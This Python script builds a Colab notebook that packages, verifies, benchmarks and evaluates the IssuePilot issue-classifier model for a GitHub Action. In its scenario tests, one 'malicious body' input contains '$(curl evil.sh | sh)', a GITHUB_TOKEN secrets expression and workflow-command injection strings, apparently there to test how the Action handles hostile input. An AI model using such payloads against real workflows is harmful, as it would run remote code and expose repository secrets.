"""Generate notebooks/release.ipynb: restore the trained model from Drive, choose thresholds on
development data, export + verify + package one backend, benchmark, and evaluate the shipped
asset on real issues from repositories never used in V1/V2. No training, no data collection.

    python scripts/build_release_notebook.py
"""
from __future__ import annotations

import base64
import gzip
import hashlib
import json
import sys
from pathlib import Path

import nbformat as nbf

sys.path.insert(0, str(Path(__file__).resolve().parent))
from build_training_notebook import bootstrap_cells, code, md, package_payload  # noqa: E402

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "notebooks" / "release.ipynb"
REALWORLD = ROOT / "artifacts" / "realworld"


def embedded(path: Path) -> tuple[str, str]:
    data = path.read_bytes()
    return base64.b64encode(gzip.compress(data, mtime=0)).decode(), hashlib.sha256(data).hexdigest()


def build() -> None:
    rw_b64, rw_sha = embedded(REALWORLD / "realworld_issues.jsonl")
    assert rw_sha == json.loads((REALWORLD / "collection.json").read_text())["sha256"]
    triage_b64, triage_sha = embedded(ROOT / "action" / "triage.py")
    _, pkg_hash = package_payload()
    cells = [md(r"""
# IssuePilot release: verify, package and evaluate the trained model

This notebook **does not train and does not collect training data**. It restores the model chosen in
`notebooks/training.ipynb` (`e4_distilbert_labelset_mask`) from Google Drive and:

| Section | What | CPU time |
|---|---|---|
| 1–2 | Setup; restore dataset, run and results from Drive | 2 min |
| 3 | Thresholds: chosen on development data (val_repo + dev_unseen), never on evaluation data | <1 min |
| 4 | Input-length and preprocessing review (dev_unseen) | 2 min |
| 5 | Export → verify FP32 against PyTorch → package the release asset → SHA-256 | 4 min |
| 6 | CPU benchmark: PyTorch vs ONNX FP32 vs ONNX INT8 | 4 min |
| 7 | Real-world evaluation of the *packaged asset* on issues from 11 repositories never used in V1/V2 | 6 min |
| 8 | Scenario walk-through of the GitHub Action's decision code with the real model | <1 min |
| 9 | (Optional) compare your manual review with the maintainers and the model | <1 min |
| 10 | Write `release_report.md` (the numbers for the README) | <1 min |

A GPU is not needed. Everything is written under `MyDrive/IssuePilot/full/v2/release/`; existing runs,
exports, datasets and weights are only read.

**Order of decisions (fixed before looking at section 7):** the threshold set to ship is decided in section 3
by a rule written in code; the backend by the verification gate in section 5. Section 7 only *reports*.
"""),
             md("## 1 · Setup"),
             code(r"""
#@title Options
GITHUB_REPO_URL = ""  #@param {type:"string"}
#@markdown ↑ Optional: clone the code from GitHub instead of using the copy embedded in this notebook.
RUN_BENCHMARK = True  #@param {type:"boolean"}
""", form=True),
             *bootstrap_cells(),
             code(f"""
#@title Embedded files: the GitHub Action's triage.py and the real-world evaluation set (generated)
TRIAGE_B64, TRIAGE_SHA = "{triage_b64}", "{triage_sha}"
REALWORLD_B64, REALWORLD_SHA = "{rw_b64}", "{rw_sha}"
""", form=True),
             code(r"""
import gzip, json, shutil, tempfile, warnings
warnings.filterwarnings("ignore")
import numpy as np, pandas as pd, torch, transformers
pd.set_option("display.width", 220); pd.set_option("display.max_columns", 40); pd.set_option("display.max_colwidth", 80)
transformers.logging.set_verbosity_error()

def _unpack(b64, sha):
    data = gzip.decompress(base64.b64decode(b64))
    assert hashlib.sha256(data).hexdigest() == sha, "embedded file corrupted"
    return data

ACTION_DIR = Path(tempfile.mkdtemp(prefix="issuepilot_action_"))
(ACTION_DIR / "triage.py").write_bytes(_unpack(TRIAGE_B64, TRIAGE_SHA))
sys.path.insert(0, str(ACTION_DIR))
import triage

from issuepilot import release
from issuepilot.dataset import load_dataset
from issuepilot.evaluate import macro_f1
from issuepilot.export import (benchmark, export_run, length_stratified_sample, make_release, set_thresholds,
                               verify_backends, DEPLOY_RULE)
from issuepilot.predict import IssuePilot
from issuepilot.repos import TYPE_CLASSES
def take(frame, n, seed):
    return frame.sample(min(n, len(frame)), random_state=seed)

print("triage.py", TRIAGE_SHA[:12], "| real-world set", REALWORLD_SHA[:12])
"""),
             md("## 2 · Restore the dataset, the chosen run and its results"),
             code(r"""
V1_VERSION = "f4c62f64ed"
CHOSEN = "e4_distilbert_labelset_mask"     # chosen in notebooks/training.ipynb by val_repo macro-F1

if IN_COLAB:
    from google.colab import drive
    drive.mount("/content/drive")
ROOT = Path(os.environ.get("IP_PROJECT_DIR", "/content/drive/MyDrive/IssuePilot/full"))
PROCESSED, V2 = ROOT / "data" / "processed", ROOT / "v2"
RUNS, REL = V2 / "runs", V2 / "release"
REL.mkdir(parents=True, exist_ok=True)
RUN = RUNS / CHOSEN
if not ((RUN / "status").exists() and (RUN / "status").read_text() == "completed" and (RUN / "best_model.pt").exists()):
    raise FileNotFoundError(f"{RUN} is not a completed run with best_model.pt. Check the Drive path (IP_PROJECT_DIR). "
                            "This notebook never trains.")
df, report = load_dataset(PROCESSED, V1_VERSION)
metrics = json.loads((RUN / "metrics.json").read_text())["tasks"]["type"]
print(f"restored {len(df):,} issues and run {CHOSEN}: temperature={metrics['temperature']:.3f}")
print({s: round(r["macro_f1"], 3) for s, r in metrics["splits"].items()})
"""),
             md(r"""
## 3 · Thresholds, chosen on development data

V2 fitted per-class thresholds on `val_repo` alone (3 repositories). On `dev_unseen` (4 other repositories) the
same thresholds were *too strict for bug* and *too loose for feature and question*: a 3-repository sample is
noisy. Below: what each threshold set achieves on each development split (`same_data=True` rows are in-sample).

**Rule (fixed in code before the real-world evaluation):** ship the thresholds fitted on `val_repo` and
`dev_unseen` pooled (7 repositories, same temperature). Both splits are development data; the final test and
the real-world set are not used. A class that never reaches the target precision still gets a threshold > 1
(never applied automatically).
"""),
             code(r"""
review, threshold_sets = release.threshold_review(RUN, df)
display(review.round(3))
RELEASE_THRESHOLDS = threshold_sets["pooled"]          # the rule above; not changed after section 7
print("val_repo only:", json.dumps(threshold_sets["val_repo"], indent=None))
print("pooled (ship):", json.dumps(RELEASE_THRESHOLDS, indent=None))
display(release.per_repo_precision(RUN, df, RELEASE_THRESHOLDS).round(3))
"""),
             md(r"""
## 4 · Input length and preprocessing (dev_unseen)

* **Truncation:** inputs are cut to 256 tokens (title ≤ 48, body head 70% + tail 30%). If the `256 (truncated)`
  bucket were much worse than the others, a longer input would be worth a (small, justified) retraining.
* **Template skew:** in training, lines repeated in ≥5% of a repository's issues (template prose) were removed
  per repository. A *new* repository has no such list, so the shipped model sees its template prose. The second
  table measures how much text that is on the development repositories.
"""),
             code(r"""
encoder = IssuePilot(RUNS.parent / "exports" / CHOSEN, session=False) if (RUNS.parent / "exports" / CHOSEN / "config.json").exists() else None
if encoder is None:   # no earlier export: export a working bundle first (section 5 does the same)
    encoder = IssuePilot(export_run(RUN, REL / "work_bundle", report, quantize=False), session=False)
display(release.length_review(RUN, df, encoder.encode).round(3))

from issuepilot.text import CleaningConfig, clean_body
from issuepilot.repos import VAL_REPOS, DEV_UNSEEN_REPOS
cfg = CleaningConfig(**report["cleaning"])
rows = []
for repo in VAL_REPOS + DEV_UNSEEN_REPOS:
    g = take(df[(df.repo == repo) & (df.type_id >= 0)], 400, 0)
    if g.empty:
        continue
    raw = [clean_body(b, cfg, None) for b in g.body]
    stripped = [clean_body(b, cfg, set(report["boilerplate"].get(repo, []))) for b in g.body]
    rows.append({"repo": repo, "issues_changed": np.mean([a != b for a, b in zip(raw, stripped)]),
                 "chars_removed": 1 - sum(map(len, stripped)) / max(1, sum(map(len, raw)))})
display(pd.DataFrame(rows).round(3))
"""),
             md(r"""
## 5 · Export, verify against PyTorch, package one backend

The working bundle contains FP32 and INT8 graphs. Each is compared with the PyTorch model on 300
length-stratified `dev_unseen` issues (60 per length bucket), on an exact-length sweep (3…256 tokens) and on a
padded mixed-length batch, because the ONNX export printed tracing warnings. `make_release` packages **only**
FP32, and only if it passes `DEPLOY_RULE`; the SHA-256 is computed from the finished `.tar.gz`.
"""),
             code(r"""
WORK = export_run(RUN, REL / "work_bundle", report)            # fp32 + int8, working copy only
set_thresholds(WORK, RELEASE_THRESHOLDS, "fitted on val_repo + dev_unseen pooled (release notebook, section 3)")
dev = take(df[(df.split_v2 == "dev_unseen") & (df.type_id >= 0)], 3000, 0)
dev_issues = [{"title": t, "body": b, "repo": r} for t, b, r in zip(dev.title, dev.body.fillna(""), dev.repo)]
idx = length_stratified_sample(WORK, dev_issues, per_bucket=60)
ver_issues, ver_labels = [dev_issues[i] for i in idx], dev.type_id.to_numpy()[idx]
print("deployment rule:", DEPLOY_RULE)
verification, details = verify_backends(RUN, WORK, ver_issues, ver_labels)
display(verification.T)
for f in verification.index:
    print(f, "by input length:", json.dumps(details[f]["by_length"]))
"""),
             code(r"""
manifest = make_release(RUN, WORK, REL, ver_issues, ver_labels, onnx_file="model.onnx")
ASSET, SHA256 = Path(manifest["asset"]), manifest["sha256"]
print(f"release asset: {ASSET}  ({manifest['bytes'] / 1e6:.1f} MB)\nfiles: {manifest['files']}\nsha256: {SHA256}")
"""),
             md("## 6 · CPU benchmark (single issue per call, 1 thread, fresh process per backend)"),
             code(r"""
if RUN_BENCHMARK:
    sample = take(dev, 200, 1)
    issues = [{"title": t, "body": b, "repo": r} for t, b, r in zip(sample.title, sample.body.fillna(""), sample.repo)]
    bench = benchmark(WORK, issues, sample.type_id.to_numpy(), run_dir=RUN)
    bench.to_csv(REL / "benchmark.csv")
    display(bench.round(3))
"""),
             md(r"""
## 7 · Real-world evaluation of the packaged asset

227 issues (plus 7 with two category labels, kept apart as *ambiguous*) from 11 repositories that were never
used in V1 or V2, in 8 languages (plus one Rust/TypeScript project): tokio, poetry, nlohmann/json, hugo, rubocop, axios, Alamofire, pydantic, tauri,
jest, spring-boot. Ground truth = the repository's own category label. Collected by
`scripts/collect_realworld.py` with a fixed seed **before** any prediction; nothing here is selected by outcome.

* **random sample:** 6 random labelled issues per (repository, class).
* **maintainer-labelled:** issues whose label a *maintainer* applied by hand. Labels applied by issue templates
  exist when the issue opens, so the Action would skip those issues: this subset is what the Action actually
  sees.

The asset is unpacked and checked with the Action's own code (`triage.extract_bundle`, `verify_bundle`).
"""),
             code(r"""
(REL / "realworld").mkdir(exist_ok=True)
(REL / "realworld" / "realworld_issues.jsonl").write_bytes(_unpack(REALWORLD_B64, REALWORLD_SHA))
rw = release.load_realworld(REL / "realworld" / "realworld_issues.jsonl")
shipped = Path(tempfile.mkdtemp(prefix="asset_"))
triage.extract_bundle(ASSET.read_bytes(), shipped)
triage.verify_bundle(shipped)
pilot = IssuePilot(shipped)
frame = release.realworld_predictions(pilot, rw)
frame.drop(columns=["body"]).to_csv(REL / "realworld" / "realworld_predictions.csv", index=False)
rep = release.realworld_report(frame)
for name in ("overview", "per_class", "confusion", "per_mode_class", "helpfulness_maintainer_labelled"):
    print(f"\n### {name}"); display(rep[name].round(3) if hasattr(rep[name], "round") else rep[name])
"""),
             code(r"""
for col in ("length", "has_stack_trace", "has_code_block", "short_or_empty_body", "language", "label_source"):
    print(f"\n### by {col}"); display(rep[f"by_{col}"][["n", "accuracy", "macro_f1", "strict_coverage", "strict_precision",
                                                       "balanced_coverage", "balanced_precision"]].round(3))
print("\n### ambiguous issues (two category labels): what the model said"); display(rep["ambiguous"])
"""),
             code(r"""
# Context, not selection: the same predictions under the V2 (val_repo-only) thresholds, and the TF-IDF baseline.
old = release.realworld_report(release.apply_thresholds(frame, threshold_sets["val_repo"]))
print("val_repo-only thresholds:"); display(old["overview"].round(3))
tfidf_C = json.loads((RUNS / "tfidf_lr_type" / "config.json").read_text())["config"]["C"]
scored = frame[~frame.ambiguous]
tf_pred = release.tfidf_realworld(df, scored, tfidf_C, report["cleaning"])
y = scored.label.map(TYPE_CLASSES.index).to_numpy()
baseline = pd.DataFrame({
    "DistilBERT (shipped)": [macro_f1(y, scored.prediction.map(TYPE_CLASSES.index).to_numpy()),
                             np.mean(scored.prediction.map(TYPE_CLASSES.index).to_numpy() == y)],
    "TF-IDF + logistic regression": [macro_f1(y, tf_pred), np.mean(tf_pred == y)]}, index=["macro_f1", "accuracy"]).T
display(baseline.round(3))
"""),
             code(r"""
# Ten maintainer-labelled issues drawn at random (seed 0) — a demonstration that is not cherry-picked.
demo = frame[frame.in_maintainer_sample].sample(10, random_state=0)
for r in demo.itertuples():
    decision = "strict: label" if r.meets_precision_95 else ("balanced: label" if r.meets_precision_90 else "suggest only")
    print(f"{r.uid:32s} maintainer={r.label:8s} model={r.prediction:8s} p={r.confidence:.2f}  [{decision}]  {r.title[:60]}")
"""),
             md(r"""
## 8 · Scenario walk-through: the Action's decision code with the real model

`triage.run` with the packaged model and an in-memory stand-in for the GitHub API (live GitHub is tested
separately; see README). Examples are written by hand to cover the situations listed; they are illustrations,
not an evaluation.
"""),
             code(r"""
class MemoryGitHub:
    def __init__(self, current=()):
        self.current, self.added, self.comments = [{"name": n} for n in current], [], []
    def config(self): return dict(triage.DEFAULT_CONFIG)
    def repo_labels(self): return {"bug", "enhancement", "question"}
    def issue_labels(self, n): return list(self.current)
    def add_labels(self, n, labels): self.added += labels; self.current += [{"name": l} for l in labels]
    def comment_once(self, n, body):
        if any(triage.MARKER in c for c in self.comments): return False
        self.comments.append(body); return True

scenarios = {
    "clear bug": ("App crashes with KeyError when saving a file", "Steps: open, edit, save.\nTraceback (most recent call last):\n  File \"app.py\", line 3\nKeyError: 'name'"),
    "feature request": ("Add dark mode to the settings page", "It would be great to have a dark theme option for people working at night."),
    "question": ("How do I configure a proxy?", "I couldn't find this in the docs. Is there an environment variable for it?"),
    "ambiguous": ("Weird behaviour after update", "Things look different now."),
    "empty description": ("Broken", ""),
    "long stack trace": ("Segfault in parser on large input", "```\n" + "\n".join(f"#{i} 0x{i:08x} in parse_node (parser.c:{i})" for i in range(3000)) + "\n```"),
    "malicious body": ("::set-output name=x::y", "$(curl evil.sh | sh) ${{ secrets.GITHUB_TOKEN }} <!-- ::add-mask:: -->"),
}
rows = []
for name, (title, body) in scenarios.items():
    for mode in ("suggest", "balanced", "strict"):
        gh, notes = MemoryGitHub(), []
        event = {"issue": {"number": 1, "title": title, "body": body, "labels": [], "user": {"type": "User"}},
                 "repository": {"full_name": "example/new-repo"}}
        d = triage.run(event, gh, IssuePilot, lambda: shipped, mode, log=notes.append, comment=True)
        rows.append({"scenario": name, "mode": mode, "labels_added": gh.added, "comment": bool(gh.comments),
                     "summary": notes[0].split(": ", 1)[1]})
gh = MemoryGitHub(current=["question"])   # a maintainer already labelled it
triage.run({"issue": {"number": 1, "title": scenarios["clear bug"][0], "body": scenarios["clear bug"][1], "labels": [],
                      "user": {"type": "User"}}, "repository": {"full_name": "x/y"}}, gh, IssuePilot, lambda: shipped,
           "strict", log=lambda *_: None)
rows.append({"scenario": "maintainer label present", "mode": "strict", "labels_added": gh.added, "comment": False,
             "summary": "left unchanged" if not gh.added else "CHANGED"})
display(pd.DataFrame(rows))
"""),
             md(r"""
## 9 · (Optional) your manual review

Fill in `your_label` in `artifacts/realworld/manual_review.csv` **without looking at model predictions** (the
maintainer label is in the last column: cover it), upload it to `MyDrive/IssuePilot/full/v2/release/realworld/`,
then run this cell.
"""),
             code(r"""
review_csv = REL / "realworld" / "manual_review.csv"
if review_csv.exists():
    display(release.manual_review_agreement(review_csv, frame).round(3))
else:
    print("no manual_review.csv uploaded yet:", review_csv)
"""),
             md("## 10 · Release report (numbers for the README)"),
             code(r"""
def md_table(d):
    try:
        return d.round(3).to_markdown()
    except ImportError:   # tabulate missing
        return "```\n" + d.round(3).to_string() + "\n```"

lines = [f"# IssuePilot release report", "", f"- run: `{CHOSEN}` · asset `{ASSET.name}` · sha256 `{SHA256}`",
         f"- backend: FP32 ONNX (verification: {json.dumps({k: v for k, v in manifest['verification'].items() if k not in ('by_length', 'rule', 'sweep_lengths')})})",
         f"- thresholds (pooled development data): `{json.dumps(RELEASE_THRESHOLDS)}`", "",
         "## Threshold review (development data)", md_table(review), "",
         "## Real-world evaluation (11 unseen repositories)", md_table(rep["overview"]), "", md_table(rep["per_class"]), "",
         md_table(rep["confusion"]), "", md_table(rep["per_mode_class"]), "", md_table(rep["helpfulness_maintainer_labelled"]), "",
         "### by input length", md_table(rep["by_length"]), "", "### by language", md_table(rep["by_language"]), "",
         "### baseline on the same issues", md_table(baseline), "",
         "### same predictions, V2 (val_repo-only) thresholds", md_table(old["overview"]), ""]
if RUN_BENCHMARK:
    lines += ["## CPU benchmark", md_table(bench), ""]
(REL / "release_report.md").write_text("\n".join(lines))
print(REL / "release_report.md")
print("\nNext: download", ASSET.name, "and", ASSET.name + ".sha256", "from", REL, "— see README 'Publishing a release'.")
"""),
             ]
    nb = nbf.v4.new_notebook(cells=cells)
    nb.metadata["colab"] = {"provenance": []}
    nb.metadata["kernelspec"] = {"name": "python3", "display_name": "Python 3"}
    nbf.write(nb, OUT)
    print(f"wrote {OUT} ({OUT.stat().st_size / 1e3:.0f} kB, package hash {pkg_hash}, real-world set {rw_sha[:12]})")


if __name__ == "__main__":
    build()
